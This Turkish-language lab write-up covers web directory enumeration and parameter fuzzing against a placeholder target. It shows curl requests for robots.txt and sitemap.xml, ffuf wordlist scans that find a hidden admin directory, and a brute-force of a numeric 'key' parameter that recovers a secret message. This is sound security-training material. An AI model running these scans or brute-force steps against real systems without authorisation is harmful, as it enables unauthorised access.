Web uygulamalarında doğrudan bağlantılarda yer almayan gizli dizinleri, yapılandırma dosyalarını ve parametre zafiyetlerini tespit etme senaryosu: **Directory Enumeration & Parameter Fuzzing (Dizin Keşfi ve Parametre Tarama)**.

1. **Manuel Keşif İşlemleri:** Arama motoru botlarına kapatılmış hassas dizinleri ve site haritasındaki güncellenme tarihlerini görmek için terminal üzerinden `robots.txt` ve `sitemap.xml` dosyaları incelendi.
   * `curl -s http://hedef-adres/robots.txt`
   * `curl -s http://hedef-adres/sitemap.xml`

2. **Kelime Listesi (Wordlist) ile Dizin Taraması:** Sunucudaki gizli klasörleri bulmak için SecLists kütüphanesindeki `common.txt` listesi kullanılarak FFUF aracı çalıştırıldı.
   * `ffuf -u http://hedef-adres/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt`
   * Tarama sonucunda `[Status: 301]` durum koduyla yönlendirme yapan gizli dizin (`staradmin`) tespit edildi.

3. **Dosya Uzantısı Taraması (.html):** Yalnızca klasörleri değil, belirli uzantılara sahip erişilebilir sayfaları yakalamak için komuta `-e` (extension) parametresi eklendi.
   * `ffuf -u http://hedef-adres/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -e .html`
   * `[Status: 200]` yanıtı veren erişime açık `welcome.html` dosyası doğrulandı.

4. **Sayısal Parametre Fuzzing ve Yanıt Boyutu Filtreleme (`-fs`):** GET isteğindeki `key` parametresine 1 ile 10000 arasındaki sayılar gönderilerek doğru anahtar arandı.
   * Sunucu bağlantı düşmelerini önlemek için eşzamanlı istek sayısı `-t 10` ile sınırlandırıldı.
   * `ffuf -u "http://hedef-adres/index.php?key=FUZZ" -w <(seq 1 10000) -fs 2469 -t 10`
   * Hatalı denemelerin standart boyutu olan `2469` bayt `-fs` parametresiyle filtrelendi ve `2485` bayt yanıt döndüren **`2467`** anahtar değeri tespit edildi.
   * `curl -s "http://hedef-adres/index.php?key=2467"` isteği ile sayfa kaynağındaki gizli mesaja (`secret message`) ulaşıldı.


<img width="1418" height="863" alt="image" src="https://github.com/user-attachments/assets/a378629e-a4f5-4abc-9575-1ae7eb7e549e" />
<img width="1020" height="630" alt="image" src="https://github.com/user-attachments/assets/c69ef682-cd5d-42d9-ae0d-413f8cf815c4" />


